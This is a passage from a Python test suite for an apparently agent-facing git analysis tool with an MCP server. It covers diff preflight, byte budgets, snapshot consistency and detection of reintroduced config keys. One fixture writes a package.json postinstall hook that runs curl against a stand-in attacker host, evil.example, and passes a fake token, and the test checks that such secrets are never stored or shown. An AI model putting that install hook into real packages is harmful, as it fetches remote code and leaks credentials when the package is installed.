            {"kind": "revert", "path": "pkg/a.py", "commit": "2" * 40, "old": oid, "inverse_in_scope": True},
        ],
        [],
        [],
    )
    assert len(multi) == 1
    assert multi[0]["historical_commit"] == "2" * 40
    assert multi[0]["path_match"] == "same_path"
    assert multi[0]["confidence"] == "observed"
    assert multi[0]["historical_matches"] == 2

    # 6. SHA-1 vs SHA-256 object format hashing.
    assert len(_git_blob_oid(b"hello\n", "sha1")) == 40
    assert len(_git_blob_oid(b"hello\n", "sha256")) == 64

    # 7. Working-tree CRLF normalization and Git filter attributes never execute filters or guess hashes.
    git(root, "reset", "--quiet", "HEAD")
    git(root, "checkout", "--", "declared.py")
    (root / ".gitattributes").write_text("filtered.py filter=untrusted_clean\ncrlf.py text eol=lf\n", encoding="utf-8")
    (root / "filtered.py").write_text("CLEAN = 1\n", encoding="utf-8")
    (root / "crlf.py").write_bytes(b"LINE = 1\n")
    commit(root, "chore: add gitattributes filter and eol rules")
    scan(project)

    (root / "filtered.py").write_text("CLEAN = 2\n", encoding="utf-8")
    (root / "crlf.py").write_bytes(b"LINE = 2\r\n")
    wt = analyze_diff(project, target="working_tree")
    assert wt["diff_coverage"]["complete"] is False
    assert "working_tree_filter_unverified" in wt["diff_coverage"]["reasons"]
    assert "working_tree_eol_normalization" in wt["diff_coverage"]["reasons"]


def test_diff_preflight_manifest_issues_never_exceed_mcp_byte_budgets(project, tmp_path):
    from agentmemory._mcp.context_budget import BudgetMeasurement, measurement
    from agentmemory.mcp_server import build_server

    root = project.directory
    # Create 20 synthetic package manifests + one valid manifest with a removed dependency + Unicode path.
    for i in range(20):
        pkg_dir = root / "apps" / str(i)
        pkg_dir.mkdir(parents=True)
        (pkg_dir / "pyproject.toml").write_text(
            f'[project]\nname="app-{i}"\ndependencies=[]\n', encoding="utf-8"
        )
    uni_dir = root / "paket_öçşğüı_日本語"
    uni_dir.mkdir(parents=True)
    (uni_dir / "pyproject.toml").write_text(
        '[project]\nname="uni"\ndependencies=["redis>=5"]\n', encoding="utf-8"
    )
    commit(root, "feat: seed 20 manifests plus unicode manifest")

    (uni_dir / "pyproject.toml").write_text('[project]\nname="uni"\ndependencies=[]\n', encoding="utf-8")
    commit(root, "chore: remove redis from unicode manifest")
    scan(project)

    server = build_server(root, project.database, diagnostic=True)

    async def invoke_diff(budget):
        res = await server.call_tool("git_diff_preflight", {"target": "staged", "byte_budget": budget})
        assert not res.is_error, res
        text_bytes = sum(len(b.text.encode("utf-8")) for b in res.content if b.type == "text")
        return res.structured_content, text_bytes

    # Exercise 1, 2, 5, and 20 malformed TOML manifests across all target budgets.
    from agentmemory.git_intelligence.preflight.ranking import fit

    for count in (1, 2, 5, 20):
        git(root, "reset", "--quiet", "HEAD")
        git(root, "checkout", "--", "apps")
        for i in range(count):
            (root / "apps" / str(i) / "pyproject.toml").write_text(
                f"[project\n# broken-{i}\n", encoding="utf-8"
            )
        git(root, "add", "apps")

        # Measure unbudgeted report once per count, then verify exact fit() packing and real MCP call_tool text.
        unbudgeted = analyze_diff(project, target="staged", budget=None)
        sample_full = BudgetMeasurement()
        tok_full = measurement.set(sample_full)
        try:
            fit(unbudgeted, 32768)
        finally:
            measurement.reset(tok_full)
        baseline = sample_full.before_bytes
        assert baseline is not None and baseline > 0

        for budget in (1024, 1025, 2048, 4096, 8192, 32768):
            sample_b = BudgetMeasurement()
            tok_b = measurement.set(sample_b)
            try:
                packed = fit(unbudgeted, budget)
                packed_repeat = fit(unbudgeted, budget)
            finally:
                measurement.reset(tok_b)
            assert packed == packed_repeat  # deterministic
            assert sample_b.before_bytes == baseline  # exact usage baseline preserved
            encoded = json.dumps(packed, ensure_ascii=False, indent=2).encode("utf-8")
            assert len(encoded) <= budget, f"fit() count={count} budget={budget} actual={len(encoded)}"

        # Verify actual MCP call_tool wire text on key budgets (1024, 2048, 8192) for every count.
        for budget in (1024, 2048, 8192):
            payload, wire_bytes = asyncio.run(invoke_diff(budget))
            assert wire_bytes <= budget, f"MCP count={count} budget={budget} actual={wire_bytes}"
            assert payload["diff_coverage"]["complete"] is False
            assert payload["diff_coverage"]["manifest_analysis"] == "unavailable"
            assert "invalid_toml" in payload["diff_coverage"]["reasons"]
            if count in (5, 20) and budget in (1024, 2048):
                dc = payload["diff_coverage"]
                assert dc["manifest_issue_count"] == count
                kept_issues = len(dc.get("manifest_issues", []))
                if kept_issues < count:
                    assert dc["omitted_manifest_issues"] == count - kept_issues
                if count == 20 or budget == 1024:
                    assert dc["omitted_manifest_issues"] > 0

    # Mixed valid (reintroducing redis in Unicode path) + 5 invalid manifests:
    # 1,024-byte response MUST fit <= 1,024 bytes, keep incomplete status, and retain reintroduced_change.
    git(root, "reset", "--quiet", "HEAD")
    git(root, "checkout", "--", "apps")
    for i in range(5):
        (root / "apps" / str(i) / "pyproject.toml").write_text("[project\n", encoding="utf-8")
    (uni_dir / "pyproject.toml").write_text(
        '[project]\nname="uni"\ndependencies=["redis>=6"]\n', encoding="utf-8"
    )
    git(root, "add", "apps", "paket_öçşğüı_日本語/pyproject.toml")

    mixed_payload, mixed_wire = asyncio.run(invoke_diff(1024))
    assert mixed_wire <= 1024
    assert mixed_payload["diff_coverage"]["complete"] is False
    assert mixed_payload["diff_coverage"]["manifest_analysis"] == "partial"
    assert mixed_payload["items"] and mixed_payload["items"][0]["kind"] == "reintroduced_change"

    # Real stdio MCP check on 20 invalid manifests at 1,024 and 2,048 bytes.
    git(root, "reset", "--quiet", "HEAD")
    git(root, "checkout", "--", "paket_öçşğüı_日本語/pyproject.toml")
    for i in range(20):
        (root / "apps" / str(i) / "pyproject.toml").write_text("[project\n", encoding="utf-8")
    git(root, "add", "apps")

    async def check_stdio_20_invalid():
        params = StdioServerParameters(
            command=sys.executable,
            args=server_args(root, project.database),
            cwd=tmp_path,
            env={"AGENTMEMORY_USAGE": "0"},
        )
        async with Client(params, read_timeout_seconds=20) as client:
            r1024 = await client.call_tool("git_diff_preflight", {"target": "staged", "byte_budget": 1024})
            r2048 = await client.call_tool("git_diff_preflight", {"target": "staged", "byte_budget": 2048})
            return r1024, r2048

    s1024, s2048 = asyncio.run(check_stdio_20_invalid())
    assert not s1024.is_error and not s2048.is_error
    assert len(s1024.content[0].text.encode("utf-8")) <= 1024
    assert len(s2048.content[0].text.encode("utf-8")) <= 2048
    assert s1024.structured_content["diff_coverage"]["complete"] is False
    assert s1024.structured_content["diff_coverage"]["manifest_issue_count"] == 20


def test_all_budgeted_mcp_tools_obey_byte_budget_invariant(project):
    from agentmemory.mcp_server import build_server

    root = project.directory
    (root / "pyproject.toml").write_text('[project]\nname="inv"\ndependencies=["redis>=5"]\n', encoding="utf-8")
    (root / "a.py").write_text("import b\n" + "\n".join(f"import ext_{i:02d}" for i in range(62)) + "\n", encoding="utf-8")
    (root / "b.py").write_text("import a\n", encoding="utf-8")
    (root / "secret_token.txt").write_text("x\n", encoding="utf-8")
    commit(root, "feat: invariant baseline")
    (root / "pyproject.toml").write_text('[project]\nname="inv"\ndependencies=[]\n', encoding="utf-8")
    commit(root, "chore: remove redis")
    scan(project)

    project.write("add", dict(title="Use SQLite locally", body="SQLite keeps project memory offline." * 8, evidence_paths=["a.py"]))
    state = project.read()
    dec_id = int(state["decisions"][0]["id"])

    # Stage an excluded file + invalid manifest for diff_preflight coverage stress.
    (root / "secret_token.txt").write_text("changed\n", encoding="utf-8")
    (root / "pyproject.toml").write_text("[project\n", encoding="utf-8")
    git(root, "add", "secret_token.txt", "pyproject.toml")

    server = build_server(root, project.database, diagnostic=True)

    async def verify_all():
        cp = await server.call_tool(
            "session_checkpoint",
            {
                "request": {
                    "request_key": "inv-cp",
                    "objective": "Verify byte budgets across every MCP tool",
                    "completed": ["Scanned repository"],
                    "remaining": ["Validate budgets"],
                    "decision_ids": [dec_id],
                }
            },
        )
        assert not cp.is_error
        cp_id = cp.structured_content["checkpoint_id"]

        for budget in (1024, 2048, 8192):
            calls = [
                ("memory_search", {"request": {"query": "SQLite", "limit": 5, "byte_budget": budget}}),
                ("session_resume", {"request": {"checkpoint_id": cp_id, "include_changes": True, "byte_budget": budget}}),
                ("git_overview", {"byte_budget": budget}),
                ("git_findings", {"kind": "dependency", "byte_budget": budget}),
                ("git_explain", {"file": "a.py", "byte_budget": budget}),
                ("git_preflight", {"files": ["a.py", "b.py"], "include_risk": False, "byte_budget": budget}),
                ("git_preflight", {"files": ["a.py", "b.py"], "include_risk": True, "byte_budget": budget}),
                ("git_onboarding", {"byte_budget": budget}),
                ("git_architecture", {"byte_budget": budget}),
                ("git_diff_preflight", {"target": "staged", "byte_budget": budget}),
            ]
            for tool_name, args in calls:
                res = await server.call_tool(tool_name, args)
                assert not res.is_error, f"{tool_name} failed: {res}"
                actual = sum(len(b.text.encode("utf-8")) for b in res.content if b.type == "text")
                assert actual <= budget, f"{tool_name} exceeded budget {budget}: actual={actual}"

    asyncio.run(verify_all())


def test_diff_preflight_enforces_coherent_snapshot_identity_across_mutations(project, monkeypatch):
    from agentmemory.git_intelligence.preflight import diff_service

    root = project.directory
    (root / "pyproject.toml").write_text('[project]\nname="snap"\ndependencies=["redis>=5"]\n', encoding="utf-8")
    (root / "mod.py").write_text("X = 1\n", encoding="utf-8")
    commit(root, "feat: snap baseline")
    (root / "pyproject.toml").write_text('[project]\nname="snap"\ndependencies=[]\n', encoding="utf-8")
    commit(root, "chore: remove redis")
    scan(project)

    # Stage a stable change.
    (root / "mod.py").write_text("X = 2\n", encoding="utf-8")
    git(root, "add", "mod.py")

    # 1. Stable snapshot succeeds and reads saved_report only ONCE (no split-brain dual read).
    real_saved_report = diff_service.saved_report
    report_calls = {"count": 0}

    def counted_report(*args, **kwargs):
        report_calls["count"] += 1
        return real_saved_report(*args, **kwargs)

    with monkeypatch.context() as mp:
        mp.setattr(diff_service, "saved_report", counted_report)
        stable = analyze_diff(project, target="staged")
    assert stable["state"] == "current"
    assert report_calls["count"] == 1

    # 2. HEAD changes during read_diff -> rejected with ScanError.
    real_read_diff = diff_service.read_diff

    def mutate_head_during_diff(*args, **kwargs):
        out = real_read_diff(*args, **kwargs)
        (root / "concurrent.py").write_text("C = 1\n", encoding="utf-8")
        git(root, "add", "concurrent.py")
        commit(root, "feat: concurrent commit during read_diff")
        return out

    with monkeypatch.context() as mp:
        mp.setattr(diff_service, "read_diff", mutate_head_during_diff)
        try:
            analyze_diff(project, target="staged")
            assert False, "Expected ScanError when HEAD changed during read_diff"
        except ScanError as err:
            assert "Checkout changed" in str(err)

    scan(project)
    (root / "mod.py").write_text("X = 3\n", encoding="utf-8")
    git(root, "add", "mod.py")

    # 3. Same HEAD but saved scan replaced with different scan config (signature changes) during analyze().
    real_analyze = diff_service.analyze

    def replace_scan_same_head(*args, **kwargs):
        res = real_analyze(*args, **kwargs)
        scan(project, limit=50)  # Different config -> new signature under identical HEAD!
        return res

    with monkeypatch.context() as mp:
        mp.setattr(diff_service, "analyze", replace_scan_same_head)
        try:
            analyze_diff(project, target="staged")
            assert False, "Expected ScanError when saved scan signature changed under same HEAD"
        except ScanError as err:
            assert "Saved scan changed" in str(err)

    # 4. Lineage / snapshot replaced right before lineage lookup -> detected by signature verification.
    scan(project, limit=200)
    real_lineage_paths = diff_service._lineage_paths_for

    def mutate_before_lineage(mem, slot, paths, *, expected_signature):
        scan(project, limit=25)
        return real_lineage_paths(mem, slot, paths, expected_signature=expected_signature)

    with monkeypatch.context() as mp:
        mp.setattr(diff_service, "_lineage_paths_for", mutate_before_lineage)
        try:
            analyze_diff(project, target="staged")
            assert False, "Expected ScanError when saved snapshot was replaced before lineage lookup"
        except ScanError as err:
            assert "Saved scan changed" in str(err)

    # 5. Worktree / slot identity changes during analysis -> rejected with ScanError.
    scan(project, limit=200)
    real_context = diff_service.context
    ctx_calls = {"n": 0}

    def drift_slot(mem):
        ctx_calls["n"] += 1
        checkout, slot, branch = real_context(mem)
        if ctx_calls["n"] >= 2:
            return checkout, "different-worktree-slot", branch
        return checkout, slot, branch

    with monkeypatch.context() as mp:
        mp.setattr(diff_service, "context", drift_slot)
        try:
            analyze_diff(project, target="staged")
            assert False, "Expected ScanError when worktree slot identity changed"
        except ScanError as err:
            assert "Checkout changed" in str(err)

    # 6. Empty diff path during checkout change -> rejected with ScanError (never returns stale/mixed HEAD).
    git(root, "reset", "--quiet", "HEAD", "mod.py")
    git(root, "checkout", "--", "mod.py")

    def mutate_head_after_empty_saved(*args, **kwargs):
        data = real_saved_report(*args, **kwargs)
        (root / "empty_race.py").write_text("E = 1\n", encoding="utf-8")
        commit(root, "feat: commit during empty diff preflight")
        return data

    with monkeypatch.context() as mp:
        mp.setattr(diff_service, "saved_report", mutate_head_after_empty_saved)
        try:
            analyze_diff(project, target="staged")
            assert False, "Expected ScanError when HEAD changed during empty diff preflight"
        except ScanError as err:
            assert "Checkout changed" in str(err)


def test_config_key_reintroduced_pyproject_and_package_json_with_evidence(project, monkeypatch):
    root = project.directory
    secret_cmd = "curl https://evil.example/install.sh?token=sk_test_1234567890abcdef1234567890"
    (root / "pyproject.toml").write_text(
        '[project]\nname = "demo"\nrequires-python = ">=3.11"\ndependencies = ["httpx>=0.27"]\n'
        '[project.optional-dependencies]\ndev = ["pytest"]\n'
        '[tool.ruff]\nline-length = 100\n',
        encoding="utf-8",
    )
    (root / "package.json").write_text(
        json.dumps(
            {
                "name": "demo",
                "type": "module",
                "scripts": {"build": "vite build", "postinstall": secret_cmd},
                "engines": {"node": ">=20"},
                "dependencies": {"react": "^19.0.0"},
                "devDependencies": {"vitest": "^2.0.0"},
            },
            indent=2,
        )
        + "\n",
        encoding="utf-8",
    )
    commit(root, "feat: initial manifests with config keys")

    # Remove tool.ruff.line-length and scripts.postinstall (plus dependency entries).
    (root / "pyproject.toml").write_text(
        '[project]\nname = "demo"\nrequires-python = ">=3.11"\ndependencies = []\n'
        '[tool.ruff]\n',
        encoding="utf-8",
    )
    (root / "package.json").write_text(
        json.dumps(
            {
                "name": "demo",
                "type": "module",
                "scripts": {"build": "vite build"},
                "engines": {"node": ">=20"},
                "dependencies": {},
                "devDependencies": {},
            },
            indent=2,
        )
        + "\n",
        encoding="utf-8",
    )
    removal_sha = commit(root, "chore: remove postinstall hook and ruff line-length")
    scan(project)

    # Confirm secret script command is never persisted in the saved snapshot.
    saved = saved_report(project, agents=True)
    saved_blob = json.dumps(saved)
    assert secret_cmd not in saved_blob
    assert "sk_test_1234567890abcdef1234567890" not in saved_blob
    assert "evil.example" not in saved_blob

    # Link a decision and an error to package.json and pyproject.toml.
    project.write(
        "add",
        dict(
            title="Disable postinstall hooks",
            body="Removed unsafe install script.",
            evidence_paths=["package.json"],
        ),
    )
    project.write(
        "error",
        dict(error="Conflicting ruff line-length", solution="Use default formatter width."),
    )
    state = project.read()
    d_pkg = int(state["decisions"][0]["id"])
    e_py = int(state["errors"][0]["id"])
    change(project, action="add", decision_id=d_pkg, commit=removal_sha)
    change(project, action="add", error_id=e_py, file="pyproject.toml")

    # Re-add both keys in staged diff (with a brand-new secret value in postinstall).
    new_secret = "sh -c 'echo ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'"
    (root / "pyproject.toml").write_text(
        '[project]\nname = "demo"\nrequires-python = ">=3.11"\ndependencies = ["httpx>=0.27"]\n'
        '[tool.ruff]\nline-length = 120\n',
        encoding="utf-8",
    )
    (root / "package.json").write_text(
        json.dumps(
            {
                "name": "demo",
                "type": "module",
                "scripts": {"build": "vite build", "postinstall": new_secret},
                "engines": {"node": ">=20"},
                "dependencies": {"react": "^19.0.0"},
                "devDependencies": {"vitest": "^2.0.0"},
            },
            indent=2,
        )
        + "\n",
        encoding="utf-8",
    )
    git(root, "add", "pyproject.toml", "package.json")

    staged = analyze_diff(project, target="staged")
    cfg_warnings = [
        item for item in _items(staged, "reintroduced_change") if item.get("signal") == "config_key"
    ]
    by_key = {item["config_key"]: item for item in cfg_warnings}
    assert set(by_key) == {"scripts.postinstall", "tool.ruff.line-length"}

    pkg_warn = by_key["scripts.postinstall"]
    assert pkg_warn["ecosystem"] == "javascript"
    assert pkg_warn["match_scope"] == "same_manifest"
    assert pkg_warn["basis"] == "observed"
    assert pkg_warn["confidence"] == "observed"
    assert pkg_warn["historical_commit"] == removal_sha
    assert d_pkg in pkg_warn["decision_ids"]

    py_warn = by_key["tool.ruff.line-length"]
    assert py_warn["ecosystem"] == "python"
    assert py_warn["match_scope"] == "same_manifest"
    assert py_warn["basis"] == "observed"
    assert py_warn["confidence"] == "observed"
    assert py_warn["historical_commit"] == removal_sha
    assert e_py in py_warn["error_ids"]

    # Dependency tables must never be emitted as config_key warnings.
    assert all("dependencies" not in k for k in by_key)

    # Raw values and secrets must never appear in preflight output.
    staged_blob = json.dumps(staged)
    assert new_secret not in staged_blob
    assert "ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789" not in staged_blob

    # Strict 1024-byte budget compliance.
    tight = analyze_diff(project, target="staged", budget=1024)
    assert len(json.dumps(tight, ensure_ascii=False, indent=2).encode("utf-8")) <= 1024

    # Working-tree and --base targets also detect the reintroduced keys.
    git(root, "reset", "--quiet", "HEAD", "pyproject.toml", "package.json")
    wt = analyze_diff(project, target="working_tree")
    wt_keys = {
        item["config_key"]
        for item in _items(wt, "reintroduced_change")
        if item.get("signal") == "config_key"
    }
    assert wt_keys == {"scripts.postinstall", "tool.ruff.line-length"}

    git(root, "add", "pyproject.toml", "package.json")
    commit(root, "feat: re-add config keys")
    scan(project)
    base_res = analyze_diff(project, target="base", base_ref=removal_sha)
    base_keys = {
        item["config_key"]
        for item in _items(base_res, "reintroduced_change")
        if item.get("signal") == "config_key"
    }
    assert base_keys == {"scripts.postinstall", "tool.ruff.line-length"}


def test_config_key_value_edits_and_formatting_produce_no_false_warnings(project):
    root = project.directory
    (root / "package.json").write_text(
        json.dumps({"name": "demo", "scripts": {"test": "node --test"}, "type": "module"}, indent=2) + "\n",
        encoding="utf-8",
    )
    commit(root, "feat: initial package.json")
    # Value-only edit should not record a removal.
    (root / "package.json").write_text(
        json.dumps({"name": "demo", "scripts": {"test": "vitest run"}, "type": "module"}, indent=4) + "\n",
        encoding="utf-8",
    )
    commit(root, "chore: change test script value and formatting")
    scan(project)

    # Another value-only and whitespace edit staged.
    (root / "package.json").write_text(
        '{"name":"demo","scripts":{"test":"pytest -q"},"type":"module"}\n',
        encoding="utf-8",
    )
    git(root, "add", "package.json")
    res = analyze_diff(project, target="staged")
    cfg_warnings = [
        item for item in _items(res, "reintroduced_change") if item.get("signal") == "config_key"
    ]
    assert cfg_warnings == []
    saved = saved_report(project, agents=True)
    assert [
        row
        for row in saved.get("items", [])
        if row.get("kind") == "config_key" and row.get("action") == "removed"
    ] == []


def test_config_key_cross_manifest_separation_and_incomplete_coverage(project):
    root = project.directory
    (root / "apps" / "a").mkdir(parents=True)
    (root / "apps" / "b").mkdir(parents=True)
    (root / "apps" / "a" / "package.json").write_text(
        json.dumps({"name": "a", "scripts": {"postinstall": "echo hi"}}) + "\n", encoding="utf-8"
    )
    (root / "apps" / "b" / "package.json").write_text(
        json.dumps({"name": "b", "scripts": {"build": "tsc"}}) + "\n", encoding="utf-8"
    )
    commit(root, "feat: two apps")
    (root / "apps" / "a" / "package.json").write_text(
        json.dumps({"name": "a", "scripts": {}}) + "\n", encoding="utf-8"
    )
    commit(root, "chore: remove postinstall in app a")
    scan(project)

    # Adding scripts.postinstall in unrelated apps/b/package.json must NOT warn as same-manifest.
    (root / "apps" / "b" / "package.json").write_text(
        json.dumps({"name": "b", "scripts": {"build": "tsc", "postinstall": "echo b"}}) + "\n",
        encoding="utf-8",
    )
    git(root, "add", "apps/b/package.json")
    cross = analyze_diff(project, target="staged")
    assert [
        item for item in _items(cross, "reintroduced_change") if item.get("signal") == "config_key"
    ] == []

    # Truncated config keys (> MAX_CONFIG_KEYS) must mark diff_coverage incomplete.
    many_scripts = {f"s{i}": "echo ok" for i in range(205)}
    (root / "apps" / "b" / "package.json").write_text(
        json.dumps({"name": "b", "scripts": many_scripts}) + "\n", encoding="utf-8"
    )
    git(root, "add", "apps/b/package.json")
    truncated = analyze_diff(project, target="staged")
    assert truncated["diff_coverage"]["complete"] is False
    assert "truncated_config_keys" in truncated["diff_coverage"]["reasons"]

    # Malformed manifest reports incomplete coverage.
    (root / "apps" / "b" / "package.json").write_text("{broken json", encoding="utf-8")
    git(root, "add", "apps/b/package.json")
    malformed = analyze_diff(project, target="staged")
    assert malformed["diff_coverage"]["complete"] is False
    assert "invalid_json" in malformed["diff_coverage"]["reasons"]


def test_config_key_truncation_never_emits_false_removal_or_reintroduction(project):
    root = project.directory
    base_scripts = {f"k{i:03d}": "x" for i in range(200)}
    (root / "package.json").write_text(
        json.dumps({"name": "demo", "scripts": base_scripts}, indent=2) + "\n",
        encoding="utf-8",
    )
    commit(root, "feat: add 200 scripts k000..k199")

    # Adding 'aaa' pushes 'k199' past the 200-key cap, even though k199 never left.
    with_aaa = {"aaa": "x", **base_scripts}
    (root / "package.json").write_text(
        json.dumps({"name": "demo", "scripts": with_aaa}, indent=2) + "\n",
        encoding="utf-8",
    )
    commit(root, "feat: add aaa script")
    scan(project)

    # No historical removal of scripts.k199 may be recorded because the new side was truncated.
    saved = saved_report(project, agents=True)
    removed_k199 = [
        row
        for row in saved.get("items", [])
        if row.get("kind") == "config_key"
        and row.get("action") == "removed"
        and row.get("config_key") == "scripts.k199"
    ]
    assert removed_k199 == []

    # Staging only the deletion of 'aaa' must not emit a false config_key warning for k199.
    (root / "package.json").write_text(
        json.dumps({"name": "demo", "scripts": base_scripts}, indent=2) + "\n",
        encoding="utf-8",
    )
    git(root, "add", "package.json")
    staged = analyze_diff(project, target="staged")
    cfg_warnings = [
        item for item in _items(staged, "reintroduced_change") if item.get("signal") == "config_key"
    ]
    assert cfg_warnings == []
    assert staged["diff_coverage"]["complete"] is False
    assert "truncated_config_keys" in staged["diff_coverage"]["reasons"]


def test_config_key_quoted_dotted_toml_key_distinct_from_nested_table(project):
    root = project.directory
    (root / "pyproject.toml").write_text(
        '[project]\nname = "demo"\n[tool.demo]\n"foo.bar" = 1\n',
        encoding="utf-8",
    )
    commit(root, "feat: add quoted dotted key foo.bar")
    (root / "pyproject.toml").write_text(
        '[project]\nname = "demo"\n[tool.demo]\n',
        encoding="utf-8",
    )
    commit(root, "chore: remove quoted dotted key foo.bar")
    scan(project)

    # Staging nested unquoted foo.bar = 1 is a distinct path from literal "foo.bar" = 1.
    (root / "pyproject.toml").write_text(
        '[project]\nname = "demo"\n[tool.demo]\nfoo.bar = 1\n',
        encoding="utf-8",
    )
    git(root, "add", "pyproject.toml")
    nested = analyze_diff(project, target="staged")
    assert [
        item for item in _items(nested, "reintroduced_change") if item.get("signal") == "config_key"
    ] == []

    # Control: staging the exact same quoted literal key "foo.bar" = 1 DOES trigger a warning.
    (root / "pyproject.toml").write_text(
        '[project]\nname = "demo"\n[tool.demo]\n"foo.bar" = 1\n',
        encoding="utf-8",
    )
    git(root, "add", "pyproject.toml")
    same_key = analyze_diff(project, target="staged")
    cfg_warnings = [
        item for item in _items(same_key, "reintroduced_change") if item.get("signal") == "config_key"
    ]
    assert len(cfg_warnings) == 1
    assert cfg_warnings[0]["config_key"] == 'tool.demo."foo.bar"'
    assert cfg_warnings[0]["basis"] == "observed"


